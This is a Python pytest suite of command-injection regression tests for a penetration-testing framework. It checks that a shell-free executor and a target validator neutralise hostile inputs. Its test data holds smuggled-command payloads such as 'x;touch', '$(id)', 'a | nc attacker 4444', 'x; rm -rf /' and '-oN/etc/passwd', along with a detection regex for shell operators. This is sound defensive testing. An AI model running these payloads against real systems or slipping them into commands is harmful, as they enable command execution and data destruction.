#!/usr/bin/env python3
"""
Command-injection regression tests for BlackSentinel Strike.

These prove that operator- or target-supplied values (hostnames, URLs, banners,
file names) can never break out of the command they are placed in. The whole
framework now executes external tools WITHOUT a shell (modules.safe_exec), so a
target such as ``x; touch /tmp/pwned`` is handed to the tool as inert argv
tokens and the extra ``touch`` is never run.

No scan is ever run against a third-party host here: the tests either use
harmless local binaries (echo/printf) that are present everywhere, or they
record the argv that *would* be executed without running the real tool.
"""

import os
import sys
import subprocess
import tempfile
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from modules import safe_exec  # noqa: E402
from modules.web import WebExplorer  # noqa: E402


@pytest.fixture
def marker(tmp_path):
    """A path that must NOT exist after an injection attempt."""
    return tmp_path / "pwned"


# Payloads an attacker would smuggle through a hostname/URL field. Hostnames and
# URLs cannot contain spaces, so the realistic ones have none; a couple of
# space-bearing ones are included to show they still never reach a shell.
INJECTIONS = [
    "x;touch{m}",
    "x&&touch{m}",
    "x||touch{m}",
    "x|touch{m}",
    "x`touch{m}`",
    "x$(touch{m})",
    "x;touch {m}",
    "x && touch {m}",
]


# --------------------------------------------------------------------------- #
# safe_exec.run  -- pure argv, no shell, no pipe interpretation
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize("tpl", INJECTIONS)
def test_run_is_shell_free(marker, tpl):
    payload = tpl.format(m=marker)
    # Mimics how a module builds a command: a fixed tool + an untrusted value.
    safe_exec.run(f"echo scanning {payload}", capture_output=True, text=True)
    assert not marker.exists(), f"injection executed via run(): {payload!r}"


@pytest.mark.parametrize("tpl", INJECTIONS)
def test_run_capture_is_shell_free(marker, tpl):
    payload = tpl.format(m=marker)
    # A template that genuinely uses a pipe + redirect, like the legacy code.
    safe_exec.run_capture(f"echo scanning {payload} 2>/dev/null | cat")
    assert not marker.exists(), f"injection executed via run_capture(): {payload!r}"


@pytest.mark.parametrize("tpl", INJECTIONS)
def test_completed_is_shell_free(marker, tpl):
    payload = tpl.format(m=marker)
    cp = safe_exec.completed(f"echo scanning {payload}")
    assert isinstance(cp, subprocess.CompletedProcess)
    assert not marker.exists(), f"injection executed via completed(): {payload!r}"


def test_run_passes_injection_as_single_token(marker):
    # The ';' etc. end up inside argv tokens, never as shell syntax.
    payload = f"x;touch{marker}"
    cp = safe_exec.run(["echo", payload], capture_output=True, text=True)
    assert cp.stdout.strip() == payload
    assert not marker.exists()


def test_real_pipeline_semantics_preserved():
    # Real pipelines are expressed as a list of argv lists (shell-free).
    out, _, rc = safe_exec.run_capture([["printf", "a\\nb\\na\\n"], ["grep", "a"], ["wc", "-l"]])
    assert out.strip() == "2"
    assert rc == 0
    out, _, _ = safe_exec.run_capture([["printf", "hello\\n"], ["tr", "a-z", "A-Z"]])
    assert out.strip() == "HELLO"


def test_string_pipe_does_not_pipe():
    # The string form no longer splits on '|': it is one inert command, so an
    # interpolated value can never open a pipe stage.
    out, _, _ = safe_exec.run_capture("echo a | grep a")
    assert out.strip() == "a | grep a"


def test_run_capture_does_not_interpret_and_or(marker):
    # && and || are NOT interpreted by run_capture: an injected chain is inert.
    safe_exec.run_capture(f"echo x && touch {marker}")
    assert not marker.exists()
    safe_exec.run_capture(f"false || touch {marker}")
    assert not marker.exists()
    # completed_pipe (used by modules for real pipes) is safe for no-space targets
    safe_exec.completed_pipe(f"echo scan x&&touch{marker} | cat")
    assert not marker.exists()


# --------------------------------------------------------------------------- #
# validate_target -- option- and metacharacter-injection gate
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize("bad", [
    "-oG/tmp/x",                 # option injection (leading '-')
    "--script=evil",
    "x; touch /tmp/pwned",       # command separator
    "a | nc attacker 4444",      # pipe
    "a && reboot",               # chain
    "$(id)", "`id`",             # command substitution
    "a>b", "a<b",                # redirection
    "host name",                 # whitespace
    "",                          # empty
])
def test_validate_target_rejects(bad):
    with pytest.raises(safe_exec.UnsafeCommandError):
        safe_exec.validate_target(bad)


@pytest.mark.parametrize("good", [
    "192.168.1.100", "10.0.0.0/24", "example.com",
    "sub.domain.test", "host-1", "2001:db8::1",
])
def test_validate_target_accepts(good):
    assert safe_exec.validate_target(good) == good


def test_validate_target_used_in_nmap_discovery(monkeypatch):
    import modules.network_utils as nu
    calls = []
    monkeypatch.setattr(safe_exec, "run_capture",
                        lambda c, **k: calls.append(c) or ("", "", 0))
    out = nu.run_nmap_discovery("-oN/etc/passwd")
    assert calls == [], "a '-'-leading target must be rejected before execution"
    assert "Error" in out or "error" in out.lower()


# --------------------------------------------------------------------------- #
# End-to-end through a real module (the gobuster example from the task)
# --------------------------------------------------------------------------- #
def test_directory_bruteforce_is_shell_free(marker, monkeypatch):
    """The target's ';touch' must reach gobuster as one inert argv token."""
    recorded = {}

    def fake_popen(argv, **kwargs):
        recorded["argv"] = argv
        recorded["is_list"] = isinstance(argv, (list, tuple))
        recorded["shell"] = kwargs.get("shell", False)

        class _P:
            stdout = iter(())
            returncode = 0

            def communicate(self, timeout=None):
                return ("", "")

            def wait(self, timeout=None):
                return 0
        return _P()

    monkeypatch.setattr(subprocess, "Popen", fake_popen)
    evil = f"http://x;touch{marker}"
    WebExplorer().directory_bruteforce(evil)

    assert recorded.get("is_list"), "command must be an argv list, not a shell string"
    assert recorded.get("shell") is False, "no shell may be used"
    # the injected target is one token given to gobuster's -u, not shell syntax
    assert evil in recorded["argv"]
    assert not marker.exists()


def test_directory_bruteforce_rejects_option_target():
    # A '-'-leading target (nmap/gobuster option injection) is refused fail-closed.
    with pytest.raises(safe_exec.UnsafeCommandError):
        WebExplorer().directory_bruteforce("-oN/tmp/evil")


def test_directory_bruteforce_rejects_whitespace_target():
    # Whitespace would smuggle extra argv tokens / a new pipe stage.
    with pytest.raises(safe_exec.UnsafeCommandError):
        WebExplorer().directory_bruteforce("http://x; touch /tmp/pwned")


def test_directory_bruteforce_runs_nothing_extra(marker, monkeypatch):
    """A no-space injected target reaches the tool as one inert argv token; the
    only process ever spawned is the intended tool -- never a shell, never
    'touch'."""
    spawned = []
    real_popen = subprocess.Popen

    def recording_popen(argv, **kwargs):
        spawned.append(argv)
        return real_popen([sys.executable, "-c", ""], **{
            k: v for k, v in kwargs.items() if k in ("stdin", "stdout", "stderr", "text")
        })

    monkeypatch.setattr(subprocess, "Popen", recording_popen)
    WebExplorer().directory_bruteforce(f"http://x;touch{marker}")
    assert not marker.exists()
    for argv in spawned:
        assert isinstance(argv, (list, tuple))
        assert argv[0] not in ("/bin/sh", "sh", "bash", "touch")


# --------------------------------------------------------------------------- #
# #1 Arbitrary file write via redirection must be refused, not performed
# --------------------------------------------------------------------------- #
@pytest.mark.parametrize("payload", ["x > {m}", "x >> {m}", "x 2> {m}", "x < {m}"])
def test_redirection_write_is_refused(marker, payload):
    cmd = f"echo scanning {payload.format(m=marker)}"
    for fn in (safe_exec.run, safe_exec.completed, safe_exec.run_capture):
        try:
            fn(cmd)
        except safe_exec.UnsafeCommandError:
            pass
        assert not marker.exists(), f"{fn.__name__} wrote a file via {payload!r}"


def test_devnull_and_merge_still_work():
    assert safe_exec.completed("echo hi 2>/dev/null").stdout.strip() == "hi"
    # 2>&1 merge on a single command
    cp = safe_exec.completed("ls /nonexistent_xyz 2>&1")
    assert cp.returncode != 0 and cp.stdout  # stderr merged into stdout


def test_tilde_not_expanded():
    # No shell, so ~ is a literal argv token, never an expansion.
    assert safe_exec.completed("echo ~/x").stdout.strip() == "~/x"


# --------------------------------------------------------------------------- #
# #2 Option injection rejected through real module functions (not just safe_exec)
# --------------------------------------------------------------------------- #
def test_recon_rejects_option_and_whitespace_targets(monkeypatch):
    import modules.recon as recon
    # must never execute anything for a dangerous target
    monkeypatch.setattr(safe_exec, "run", lambda *a, **k: pytest.fail("ran"))
    monkeypatch.setattr(safe_exec, "completed", lambda *a, **k: pytest.fail("ran"))
    monkeypatch.setattr(safe_exec, "completed_pipe", lambda *a, **k: pytest.fail("ran"))
    r = recon.ReconScanner() if hasattr(recon, "ReconScanner") else None
    if r is None:  # class name guard
        import inspect
        cls = next(c for _, c in inspect.getmembers(recon, inspect.isclass)
                   if hasattr(c, "port_scan"))
        r = cls()
    for bad in ("-oN/tmp/x", "x; rm -rf /", "a b"):
        with pytest.raises(safe_exec.UnsafeCommandError):
            r.port_scan(bad)


# --------------------------------------------------------------------------- #
# Static invariants: no unsafe execution pattern may reappear in the codebase
# --------------------------------------------------------------------------- #
import ast  # noqa: E402

_REPO = Path(__file__).resolve().parent.parent


def _py_files():
    for p in [_REPO / "app.py", _REPO / "quick_start.py"] + sorted((_REPO / "modules").glob("*.py")):
        yield p


def test_no_shell_true_outside_audited_helper():
    """The ONLY subprocess call with shell=True is modules/safe_exec.py::sh."""
    offenders = []
    for p in _py_files():
        tree = ast.parse(p.read_text())
        for node in ast.walk(tree):
            if isinstance(node, ast.Call):
                for kw in node.keywords:
                    if kw.arg == "shell" and isinstance(kw.value, ast.Constant) and kw.value.value is True:
                        # allowed only inside safe_exec.sh
                        if p.name != "safe_exec.py":
                            offenders.append(f"{p.name}:{node.lineno}")
    assert offenders == [], f"shell=True outside audited helper: {offenders}"


def test_no_os_system_or_popen():
    bad = []
    for p in _py_files():
        tree = ast.parse(p.read_text())
        for node in ast.walk(tree):
            if isinstance(node, ast.Attribute) and isinstance(node.value, ast.Name):
                if node.value.id == "os" and node.attr in ("system", "popen"):
                    bad.append(f"{p.name}:{node.lineno} os.{node.attr}")
    assert bad == [], f"os.system/os.popen found: {bad}"


# --------------------------------------------------------------------------- #
# Functional: the shell-free path still invokes the real tool with expected argv
# --------------------------------------------------------------------------- #
def test_directory_bruteforce_invokes_tool_with_fake_gobuster(tmp_path, monkeypatch):
    """With a fake gobuster on PATH, a benign URL is passed as one -u argv token
    and the tool's output is parsed -- proving the shell-free conversion still
    drives the tool correctly."""
    bindir = tmp_path / "bin"
    bindir.mkdir()
    fake = bindir / "gobuster"
    fake.write_text(
        "#!/usr/bin/env python3\n"
        "import sys\n"
        "assert sys.argv[1] == 'dir', sys.argv\n"
        "u = sys.argv[sys.argv.index('-u') + 1]\n"
        "assert u == 'http://target.test/', u\n"
        "print('/admin               (Status: 200)')\n"
    )
    fake.chmod(0o755)
    monkeypatch.setenv("PATH", str(bindir) + os.pathsep + os.environ["PATH"])
    wl = tmp_path / "wl.txt"
    wl.write_text("admin\n")
    found = WebExplorer().directory_bruteforce("http://target.test/", wordlist=str(wl))
    assert any(d["path"] == "/admin" and d["status"] == "200" for d in found), found


# --------------------------------------------------------------------------- #
# #1 (round 2): decisions no longer key off a word a broken operator printed
# --------------------------------------------------------------------------- #
def test_container_socket_escape_requires_real_socket(tmp_path):
    """The Docker-socket escape must NOT proceed when the path is not a socket
    (previously `test -S ... && echo exists || echo missing` printed neither, so
    the absence of 'socket_missing' falsely triggered a privileged container)."""
    from modules.container_escape import ContainerEscape
    not_a_socket = tmp_path / "regular_file"
    not_a_socket.write_text("x")
    out = ContainerEscape().docker_socket_mount_escape(str(not_a_socket))
    assert "not found" in out
    assert "Docker socket found" not in out
    assert "privileged escape container" not in out


def test_safe_fs_predicates(tmp_path):
    f = tmp_path / "f"
    f.write_text("x")
    assert safe_exec.is_file(str(f)) is True
    assert safe_exec.is_socket(str(f)) is False
    assert safe_exec.is_socket(str(tmp_path / "missing")) is False
    assert safe_exec.is_writable(str(f)) is True
    assert safe_exec.path_exists(str(f)) is True


# --------------------------------------------------------------------------- #
# #3: a value can never open a new pipe stage when stages are argv lists
# --------------------------------------------------------------------------- #
def test_pipe_argv_list_value_cannot_open_stage(marker):
    # The malicious value is ONE argv element; the " | tee FILE | cat" inside it
    # is inert text, not pipeline syntax.
    evil = f"x | tee {marker} | cat"
    out, _, _ = safe_exec.run_capture([["echo", evil], ["cat"]])
    assert not marker.exists()
    assert out.strip() == evil


def test_pipe_argv_list_runs_real_pipeline():
    out, _, rc = safe_exec.run_capture([["printf", "a\nb\na\n"], ["grep", "a"], ["wc", "-l"]])
    assert out.strip() == "2"
    assert rc == 0


def test_bruteforce_hydra_is_argv_not_shell(monkeypatch):
    """A `--evil` username is bound as the value of -l (argv), never a new
    hydra option, and no shell is used."""
    import modules.bruteforce as bf
    seen = {}

    def fake_completed(cmd, **kw):
        seen["cmd"] = cmd
        return subprocess.CompletedProcess(cmd, 0, "", "")

    monkeypatch.setattr(safe_exec, "completed", fake_completed)
    scanner = bf.BruteForcer() if hasattr(bf, "BruteForcer") else None
    if scanner is None:
        import inspect
        cls = next(c for _, c in inspect.getmembers(bf, inspect.isclass)
                   if hasattr(c, "_run_hydra"))
        scanner = cls()
    scanner._run_hydra("1.2.3.4", "ssh", username="--evil-option", wordlist="/tmp/wl")
    cmd = seen["cmd"]
    assert isinstance(cmd, (list, tuple)), "hydra must be invoked as argv"
    assert "--evil-option" in cmd
    assert cmd[cmd.index("-l") + 1] == "--evil-option"  # bound to -l, inert


# =========================================================================== #
# Per-module conversions of operator commands (success / failure / missing)
# =========================================================================== #
def test_social_adv_gophish_uses_which(fake_tool, monkeypatch):
    from modules.social_adv import SocialEngineeringAdvanced
    s = SocialEngineeringAdvanced()
    # no fake tool on PATH -> which returns None -> "not installed"
    monkeypatch.setattr(safe_exec, "which", lambda t: None)
    assert "not installed" in s.setup_gophish("example.com")
    monkeypatch.setattr(safe_exec, "which", lambda t: "/usr/bin/gophish")
    assert "available" in s.setup_gophish("example.com")


def test_forensic_adv_metadata_success_and_missing(fake_tool):
    from modules.forensic_adv import ForensicAdvanced
    f = ForensicAdvanced()
    # missing both tools -> explicit could-not-run, never empty/clean
    out = f.disk_metadata_extraction("/tmp/x.img")
    assert "could not run" in out
    # exiftool present -> its output is used
    fake_tool("exiftool", stdout="Model: TestCam\n")
    out = f.disk_metadata_extraction("/tmp/x.img")
    assert "TestCam" in out


def test_honeypot_port_check_uses_socket():
    import socket as _socket
    from modules.honeypot_detect import HoneypotDetection
    srv = _socket.socket(_socket.AF_INET, _socket.SOCK_STREAM)
    srv.bind(("127.0.0.1", 0))
    srv.listen(1)
    port = srv.getsockname()[1]
    try:
        hp = HoneypotDetection()
        res = hp.detect_honeypot_port_unusual("127.0.0.1", ports=[port])
        assert str(port) in res and "open" in res.lower()
    finally:
        srv.close()


def test_honeypot_ssh_is_argv_remote_cmd_one_arg(monkeypatch):
    from modules.honeypot_detect import HoneypotDetection
    seen = {}
    monkeypatch.setattr(safe_exec, "completed_pipe",
                        lambda cmd, **k: seen.setdefault("cmd", cmd) or
                        subprocess.CompletedProcess(cmd, 0, "", ""))
    HoneypotDetection().detect_honeypot_open_files("1.2.3.4")
    cmd = seen["cmd"]
    assert isinstance(cmd, list) and cmd[0] == "ssh"
    assert "1.2.3.4" in cmd
    # the remote command (with its ; and 2>/dev/null) is a SINGLE argv element
    assert any(";" in part and "/proc/version" in part for part in cmd)


def test_network_adv_flood_fallback_and_success(fake_tool):
    import inspect
    import modules.network_adv as na
    cls = next(c for _, c in inspect.getmembers(na, inspect.isclass) if hasattr(c, "test_http_flood"))
    obj = cls()
    # missing ab -> the fallback message, never empty
    out = obj.test_http_flood("127.0.0.1")
    assert "ab not available" in out
    # ab present -> its output used
    fake_tool("ab", stdout="Requests per second: 42\n")
    out = obj.test_http_flood("127.0.0.1")
    assert "42" in out


def test_network_adv_run_lines_filters(fake_tool):
    # run_lines replaces `ps aux | grep -i X | grep -v grep`
    fake_tool("ps", stdout="root 1 ettercap -T\nroot 2 grep ettercap\nroot 3 sshd\n")
    out = safe_exec.run_lines(["ps", "aux"], contains="ettercap", exclude="grep")
    assert "ettercap -T" in out
    assert "grep ettercap" not in out
    assert "sshd" not in out


def test_run_lines_missing_tool_is_explicit():
    out = safe_exec.run_lines(["no_such_tool_zzz", "aux"], contains="x")
    assert "could not run" in out and out.strip() != ""


# =========================================================================== #
# Invariant: no uninterpreted shell operator reaches a non-shell executor
# =========================================================================== #
_EXECUTORS = {"run", "run_command", "run_command_full", "_run_cmd",
              "completed", "completed_pipe", "popen", "_run"}
# funcs that DO interpret operators (audited shell) or are argv/python helpers
# and therefore are allowed to receive operator text / are not raw executors
_ALLOWED = {"sh", "sh_text", "run_or", "run_lines", "run_first", "run_seq"}
_OP = __import__("re").compile(r" && | \|\| |; |\$\(|`|\| |;$|&&$|\|\|$|^for |^while ")


def _string_of(arg):
    """Return the literal text of a str/f-string arg, or None if it is a list
    or a runtime value. argv-list calls are intentionally exempt: each element
    is one argument, so operators inside an element (e.g. an ssh remote command)
    can never be interpreted locally."""
    if isinstance(arg, (ast.List, ast.Tuple)):
        return None
    if isinstance(arg, ast.Constant) and isinstance(arg.value, str):
        return arg.value
    if isinstance(arg, ast.JoinedStr):
        return "".join(v.value if isinstance(v, ast.Constant) else " X "
                       for v in arg.values)
    return None


def test_no_uninterpreted_operator_reaches_executor():
    """Every command string passed to a non-shell executor is a single command:
    no &&, ||, ;, |, $() or `...`. Pipelines/fallbacks/loops must use the argv
    helpers (run_or/run_lines/run_seq/run_first) or the audited shell (sh/sh_text)."""
    offenders = []
    for p in _py_files():
        tree = ast.parse(p.read_text())
        for node in ast.walk(tree):
            if not isinstance(node, ast.Call) or not node.args:
                continue
            fn = getattr(node.func, "attr", getattr(node.func, "id", ""))
            if fn not in _EXECUTORS or fn in _ALLOWED:
                continue
            text = _string_of(node.args[0])
            if text and _OP.search(text):
                offenders.append(f"{p.name}:{node.lineno}: {text[:70]}")
    assert offenders == [], "operator strings reaching a non-shell executor:\n" + "\n".join(offenders)


def test_run_seq_and_first_and_or_shell_free(marker):
    # run_seq: sequence of argv, concatenated; a metachar value stays inert
    out = safe_exec.run_seq([["echo", f"a;touch{marker}"], ["echo", "b"]])
    assert not marker.exists()
    assert "a;touch" in out and "b" in out
    # run_first: first runnable wins; missing tools -> explicit could-not-run
    assert safe_exec.run_first([["no_tool_a"], ["no_tool_b"]]).startswith("[could not run")
    assert safe_exec.run_first([["echo", "ok"]]).strip() == "ok"
